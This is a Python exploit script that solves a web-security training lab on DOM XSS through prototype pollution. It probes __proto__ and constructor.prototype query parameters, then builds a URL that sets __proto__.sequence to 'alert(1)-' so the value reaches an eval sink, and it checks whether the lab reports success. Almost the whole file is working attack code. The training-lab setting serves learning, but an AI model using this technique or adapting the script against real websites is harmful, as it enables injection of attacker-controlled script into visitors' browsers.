# python prototype_pollution_solution_2.py -t https://0a66004f040e11458077b22600fa00dc.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import argparse
import urllib.parse


class PrototypePollutionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = httpx.Client(
            http2=True, 
            timeout=30, 
            verify=False, 
            proxy=proxy, 
            follow_redirects=True
        )

    def discover_sources(self):
        patterns = [
            "__proto__[test_prop]=test",
            "__proto__.test_prop=test",
            "constructor[prototype][test_prop]=test",
            "constructor.prototype.test_prop=test",
        ]
        return [p for p in patterns if self.session.get(f"{self.url}/?{p}").status_code == 200]

    def build_payload_url(self, sequence_value="alert(1)-"):
        encoded_value = urllib.parse.quote(sequence_value, safe="")
        return f"{self.url}/?__proto__.sequence={encoded_value}"

    def trigger(self, sequence_value="alert(1)-"):
        url = self.build_payload_url(sequence_value)
        res = self.session.get(url)
        return res, url

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: DOM XSS via an alternative prototype pollution vector")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.proxy)

    print("\n[*] STEP 1: Discover prototype pollution sources")
    sources = exploit.discover_sources()
    print(f"[*] Sources: {len(sources)}")
    for s in sources:
        print(f"    [+] {s}")

    print("\n[*] STEP 2: Build payload URL (source: query string __proto__.sequence)")
    print("[*] Gadget: manager.sequence → eval sink")
    print("[*] Payload: alert(1)- (bypass +1 via subtraction operator)")

    res, url = exploit.trigger()
    print(f"[*] Exploit URL: {url} → {res.status_code}")

    print("\n[*] STEP 3: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] Open URL in browser to confirm alert(1) executes")


if __name__ == "__main__":
    main()